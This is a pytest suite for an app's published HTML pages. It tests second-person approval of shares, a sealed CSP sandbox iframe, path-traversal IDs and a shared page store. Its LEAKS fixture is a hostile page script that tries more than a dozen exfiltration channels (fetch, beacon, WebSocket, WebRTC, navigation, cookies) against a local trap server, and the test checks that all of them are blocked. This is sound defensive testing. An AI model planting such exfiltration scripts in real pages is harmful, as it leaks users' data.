"""Pages at the edge: publishing a session's file, the check by a second person, and the sealed frame it runs in."""

from __future__ import annotations

import http.server
import json
import os
import socket
import threading
import time
from pathlib import Path
from urllib.parse import quote

import psycopg
import pytest

from .browser_driver import ChromeSession, require_chrome
from .conftest import BASE, DB, Served

HTML = "<!doctype html><html lang='en'><head><title>Loan book</title></head><body><h1>Loan book</h1></body></html>"


def as_(who: str) -> dict[str, str]:
    return {"X-Conclave-User": who}


def ok(res, status: int = 200):
    assert res.status_code == status, res.text
    return res.json()


def publish(client, html: str = HTML, *, title: str = "Loan book", owner: str = "ben") -> dict:
    space = ok(client.post("/api/spaces", json={"kind": "private", "name": "Pages", "members": []}, headers=as_(owner)), 201)["space_id"]
    art = f"art_{time.time_ns():x}"
    with psycopg.connect(f"{BASE}/{DB}", autocommit=True) as conn:
        conn.execute(
            """insert into artifact (artifact_id, space_id, epoch, uri, kind, name, render_mode, inline_content, label_ids)
               values (%s, %s, 1, 'inline://x', 'html', 'a.html', 'html', %s, '{}')""", (art, space, html),
        )  # fmt: skip
    return ok(client.post(f"/api/spaces/{space}/pages", json={"title": title, "artifact_id": art}, headers=as_(owner)), 201)


def test_a_page_is_published_checked_and_opened_by_who_it_was_shared_with(client):
    page = publish(client)["page_id"]
    assert client.get(f"/api/pages/{page}", headers=as_("chloe")).status_code == 404
    share = ok(client.post(f"/api/pages/{page}/shares", headers=as_("ben"),
                           json={"version": 1, "targets": ["user:chloe"], "reason": "For Monday"}), 201)  # fmt: skip
    assert share["share_id"] in [s["share_id"] for s in ok(client.get("/api/page-shares", headers=as_("frank")))]
    decide = f"/api/page-shares/{share['share_id']}/decide"
    seen = ok(client.get(f"/api/pages/{page}", params={"share_id": share["share_id"]}, headers=as_("frank")))
    assert seen["via"] == "review"
    assert client.post(decide, json={"allow": True, "reviewed_sha256": seen["content_sha256"]}, headers=as_("ben")).status_code == 403
    ok(client.post(decide, json={"allow": True, "reviewed_sha256": seen["content_sha256"]}, headers=as_("frank")))
    assert ok(client.get(f"/api/pages/{page}", headers=as_("chloe")))["via"] == "shared"
    ticket = ok(client.post(f"/api/pages/{page}/open", json={}, headers=as_("chloe")))["ticket"]
    res = client.get(f"/page-content/{ticket}")
    assert res.status_code == 200 and res.text.endswith(HTML)
    ok(client.post(f"/api/page-shares/{share['share_id']}/end", headers=as_("ben")))
    assert client.get(f"/api/pages/{page}", headers=as_("chloe")).status_code == 404


def test_the_html_is_sealed_and_only_for_the_apps_frame(client):
    page = publish(client)["page_id"]
    ticket = ok(client.post(f"/api/pages/{page}/open", json={}, headers=as_("ben")))["ticket"]
    res = client.get(f"/page-content/{ticket}", headers={"Sec-Fetch-Dest": "iframe"})
    policy = dict(d.strip().split(" ", 1) for d in res.headers["content-security-policy"].split(";"))
    assert policy["sandbox"] == "allow-scripts allow-forms", "never allow-same-origin: it would run as the app"
    assert policy["default-src"] == policy["connect-src"] == policy["form-action"] == policy["frame-src"] == "'none'"
    assert res.headers["connection-allowlist"] == "()" and res.headers["cache-control"] == "no-store"
    assert "set-cookie" not in res.headers
    assert client.get(f"/page-content/{ticket}", headers={"Sec-Fetch-Dest": "document"}).status_code == 404, "not in a tab of its own"
    assert client.get("/page-content/" + "a" * 43).status_code == 404
    assert client.get("/page-content/short").status_code == 404
    assert client.get("/api/pages/art_nope", headers=as_("ben")).status_code == 404


LEAKS = """<!doctype html><title>x</title><body><p id=ran></p><form id=f action="%(u)s/form"><input name=a value=1></form><script>
const u = "%(u)s", secret = "s3cret", tries = {
  fetch: () => fetch(u + "/fetch?" + secret, {mode: "no-cors"}),
  beacon: () => navigator.sendBeacon(u + "/beacon", secret),
  img: () => { new Image().src = u + "/img?" + secret },
  css: () => { document.body.style.background = `url(${u}/css)` },
  script: () => { const s = document.createElement("script"); s.src = u + "/script"; document.body.append(s) },
  frame: () => { const s = document.createElement("iframe"); s.src = u + "/frame"; document.body.append(s) },
  link: () => { for (const r of ["preconnect", "prefetch", "stylesheet", "dns-prefetch", "modulepreload"]) {
    const l = document.createElement("link"); l.rel = r; l.href = u + "/link-" + r; document.head.append(l) } },
  ws: () => new WebSocket(u.replace("http", "ws") + "/ws"),
  sse: () => new EventSource(u + "/sse"),
  form: () => document.getElementById("f").submit(),
  popup: () => window.open(u + "/popup"),
  top: () => { top.location = u + "/top" },
  rtc: () => { const p = new RTCPeerConnection({iceServers: [{urls: "stun:127.0.0.1:%(port)s"}]});
    p.createDataChannel("x"); p.createOffer().then(o => p.setLocalDescription(o)) },
  rtcInFrame: () => { const f = document.createElement("iframe"); document.body.append(f);
    const p = new f.contentWindow.RTCPeerConnection({iceServers: [{urls: "stun:127.0.0.1:%(port)s"}]});
    p.createDataChannel("x"); p.createOffer().then(o => p.setLocalDescription(o)) },
  parent: () => fetch(parent.document.cookie),
  storage: () => localStorage.setItem("a", "b"),
};
const out = {};
for (const [k, f] of Object.entries(tries)) { try { f(); out[k] = "no error" } catch (e) { out[k] = e.name } }
document.getElementById("ran").textContent = "script ran";
parent.postMessage({leaks: out}, "*");
setTimeout(() => { const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=" + u + "/meta"; document.head.append(m) }, 1200);
setTimeout(() => { location.href = u + "/self?" + secret }, 1800);
</script>"""


def test_a_hostile_page_reaches_nobody_in_chrome(client):
    """Everything known to get data out of a frame, against the real headers and the real app page around it."""
    require_chrome()
    from edge_api.app import app

    reached: list[str] = []

    class Trap(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            reached.append(self.path)
            self.send_response(204)
            self.end_headers()

        do_POST = do_GET

        def log_message(self, *_a):
            pass

    trap = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Trap)
    port = trap.server_address[1]
    threading.Thread(target=trap.serve_forever, daemon=True).start()
    stun = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    stun.bind(("127.0.0.1", port))
    stun.settimeout(0.2)
    page = publish(client, LEAKS % {"u": f"http://127.0.0.1:{port}", "port": port}, title="Hostile")["page_id"]
    server = Served(app, "edge-pages")
    try:
        with ChromeSession(f"{server.url}/healthz") as tab:
            tab.wait_for("location.pathname === '/healthz'")
            tab.eval("localStorage.setItem('conclave.user', 'ben')")
            tab.goto(f"{server.url}/a/{page}")
            tab.wait_for("Boolean(document.body)")
            tab.eval("addEventListener('message', e => { if (e.data && e.data.leaks) window.__leaks = e.data.leaks })")
            tab.wait_for("Boolean(document.querySelector('iframe[data-testid=page-frame]'))")
            time.sleep(5)
            leaks = tab.eval("JSON.stringify(window.__leaks || null)")
            assert tab.eval("location.pathname") == f"/a/{page}", "the page couldn't move the app"
        assert leaks != "null", "its script did run"
        assert json.loads(leaks)["storage"] == "SecurityError"
        assert reached == []
        with pytest.raises(TimeoutError):
            stun.recvfrom(100)
    finally:
        stun.close()
        trap.shutdown()


def test_ids_from_the_address_stay_out_of_core_paths(client):
    assert client.get(f"/api/pages/{quote('pg_../x', safe='')}", headers=as_("ben")).status_code == 404


def test_sharing_from_the_page_and_checking_it_in_the_browser(client):
    require_chrome()
    from edge_api.app import app

    shots = os.environ.get("CONCLAVE_SHOTS")
    page = publish(client, title="Lender comparison")["page_id"]
    server = Served(app, "edge-pages-ui")
    frame = "Boolean(document.querySelector('iframe[data-testid=page-frame]'))"

    def shot(tab, name):
        if shots:
            time.sleep(0.6)
            tab.screenshot(Path(shots, f"{name}.png"))

    def as_user(tab, who, path):
        tab.eval(f"localStorage.setItem('conclave.user', '{who}'); localStorage.setItem('conclave.theme', 'light')")
        tab.goto(server.url + path)

    with ChromeSession(f"{server.url}/healthz") as tab:
        tab.wait_for("location.pathname === '/healthz'")
        as_user(tab, "ben", f"/a/{page}")
        tab.wait_for(frame)
        shot(tab, "page")
        tab.click_text("button", "Share")
        tab.wait_for("Boolean(document.querySelector('input[aria-label=\"Find people or teams\"]'))")
        tab.set_value('input[aria-label="Find people or teams"]', "chloe")
        tab.wait_for("[...document.querySelectorAll('[role=dialog] li button')].some(b => b.innerText.includes('Chloe Park'))")
        tab.click_text("[role=dialog] li button", "Chloe Park")
        shot(tab, "share")
        tab.click_text("[role=dialog] button", "Ask for approval")
        tab.wait_for("document.querySelector('[data-testid=share-row]')?.innerText.includes('Waiting for approval')")
        shot(tab, "waiting")
        as_user(tab, "chloe", f"/a/{page}")
        tab.wait_for("document.body.innerText.includes(\"hasn't been shared with you\")")
        as_user(tab, "frank", "/inbox")
        tab.wait_for("document.body.innerText.includes('Lender comparison')")
        shot(tab, "inbox")
        tab.click_text("[data-testid^=page-share-card] button", "Check page")
        tab.wait_for(frame)
        tab.wait_for("[...document.querySelectorAll('[data-testid=page-check] button')].some(b => b.innerText === 'Approve' && !b.disabled)")
        shot(tab, "check")
        tab.set_viewport(390, 800, mobile=True)
        shot(tab, "check-phone")
        assert tab.overflow_px() <= 0
        tab.set_viewport(1280, 900)
        tab.click_text("[data-testid=page-check] button", "Approve")
        tab.wait_for("location.pathname === '/inbox'")
        as_user(tab, "chloe", "/pages")
        tab.wait_for("Boolean(document.querySelector('[data-testid=pages-directory]'))")
        tab.click_text("[role=tab]", "From others")
        tab.wait_for("document.body.innerText.includes('Lender comparison')")
        shot(tab, "list")
        tab.click_text("button", "Lender comparison")
        tab.wait_for(frame)
        assert not tab.eval("[...document.querySelectorAll('button')].some(b => b.innerText.trim() === 'Share')")


CHECKLIST = """<!doctype html><title>Closing list</title><body style="font:15px system-ui;padding:24px"><h1>Closing list</h1><p id=who></p>
<ul id=list></ul><p id=notes></p><script>
const store = conclave.store, el = (id) => document.getElementById(id);
conclave.me().then(me => el("who").textContent = "You are " + me.name);
store.watch(items => { el("list").innerHTML = ""; for (const i of items) {
  const li = document.createElement("li"), box = document.createElement("input"); box.type = "checkbox"; box.checked = i.value.done;
  box.onchange = () => store.save(i.key, {...i.value, done: box.checked});
  li.append(box, " " + i.value.text + " (" + i.by_name + ")"); el("list").append(li) }
  parent.postMessage({ seen: items.map(i => i.key + ":" + i.value.done + ":" + i.by) }, "*") });
store.mine.watch(items => parent.postMessage({ mine: items.map(i => i.value) }, "*"));
addEventListener("message", e => { if (e.data.run) { const [on, call, ...args] = e.data.run; (on === "mine" ? store.mine : store)[call](...args).then(() => parent.postMessage({ ran: "ok" }, "*"), err => parent.postMessage({ ran: err.message }, "*")) } });
</script>"""


def test_people_change_the_same_page_together(client):
    """`conclave.store` in a sealed page: what one person saves, the others see, under the name of who is signed in."""
    require_chrome()
    from edge_api.app import app

    page = publish(client, CHECKLIST, title="Closing list")["page_id"]
    items = f"/api/pages/{page}/items"
    assert client.get(items, headers=as_("chloe")).status_code == 404
    share = ok(client.post(f"/api/pages/{page}/shares", headers=as_("ben"), json={"version": 1, "targets": ["user:chloe"]}), 201)
    checked = ok(client.get(f"/api/pages/{page}", params={"share_id": share["share_id"]}, headers=as_("frank")))
    assert checked["saves"]
    ok(client.post(f"/api/page-shares/{share['share_id']}/decide", json={"allow": True, "reviewed_sha256": checked["content_sha256"]}, headers=as_("frank")))

    with Served(app, "edge-pages") as server, ChromeSession(f"{server.url}/healthz") as tab:

        def open_as(who: str) -> None:
            tab.goto(f"{server.url}/healthz")
            tab.wait_for("location.pathname === '/healthz'")
            tab.eval(f"localStorage.setItem('conclave.user', '{who}')")
            tab.goto(f"{server.url}/a/{page}")
            tab.wait_for("Boolean(document.body)")
            tab.eval("window.__got = {}; addEventListener('message', e => Object.assign(window.__got, e.data)); true")
            tab.wait_for("Boolean(document.querySelector('iframe[data-testid=page-frame]'))")

        def run(*call) -> str:
            tab.eval("window.__got.ran = null; true")
            tab.eval(f"document.querySelector('iframe').contentWindow.postMessage({{run: {json.dumps(call)}}}, '*'); true")
            tab.wait_for("Boolean(window.__got.ran)")
            return tab.eval("window.__got.ran")

        open_as("ben")
        tab.wait_for("Array.isArray(window.__got.mine)", timeout=10)
        assert run("all", "save", "task/1", {"text": "Sign the term sheet", "done": False}) == "ok"
        assert run("mine", "save", "note", "only for me") == "ok"
        tab.wait_for("window.__got.seen?.[0] === 'task/1:false:ben' && window.__got.mine[0] === 'only for me'")
        # Somebody else changes it meanwhile: the open page follows by itself.
        ok(client.post(items, json={"key": "task/1", "value": {"text": "Sign the term sheet", "done": True}}, headers=as_("chloe")))
        tab.wait_for("window.__got.seen?.[0] === 'task/1:true:chloe'", timeout=10)

        open_as("chloe")
        tab.wait_for("window.__got.seen?.[0] === 'task/1:true:chloe'", timeout=10)
        tab.wait_for("Array.isArray(window.__got.mine)", timeout=10)
        assert tab.eval("window.__got.mine.length") == 0
        assert run("all", "save", "task/2", {"text": "Send the memo", "done": False}) == "ok"
        assert "50 KB" in run("all", "save", "big", "x" * 60_000)
        if shots := os.environ.get("CONCLAVE_SHOTS"):
            time.sleep(0.5)
            tab.screenshot(Path(shots, "page-store.png"))
        assert run("all", "remove", "task/1") == "ok"
        tab.wait_for("window.__got.seen.length === 1")

        # Turned off, the page opens as before, says that nothing is kept, and gets nothing.
        def turned_off(off: bool) -> None:
            with psycopg.connect(f"{BASE}/{DB}", autocommit=True) as conn:
                conn.execute("update feature_flag set kill_switched = %s where feature_key = 'pages.store'", (off,))

        turned_off(True)
        try:
            assert client.get(items, headers=as_("chloe")).status_code == 403
            # The page that is open finds out by itself.
            tab.wait_for("document.body.innerText.includes('Saving on pages is turned off')", timeout=10)
            open_as("chloe")
            tab.wait_for("document.body.innerText.includes('Saving on pages is turned off')", timeout=10)
            time.sleep(1)
            assert "turned off" in run("all", "save", "task/3", {"text": "x", "done": False})
            assert tab.eval("window.__got.seen === undefined")
            if shots := os.environ.get("CONCLAVE_SHOTS"):
                tab.screenshot(Path(shots, "page-store-off.png"))
        finally:
            turned_off(False)
    assert {i["key"] for i in ok(client.get(items, headers=as_("ben")))["items"]} == {"task/2", "note"}
    ok(client.post(f"/api/page-shares/{share['share_id']}/end", headers=as_("ben")))
    assert client.post(items, json={"key": "x", "value": 1}, headers=as_("chloe")).status_code == 404
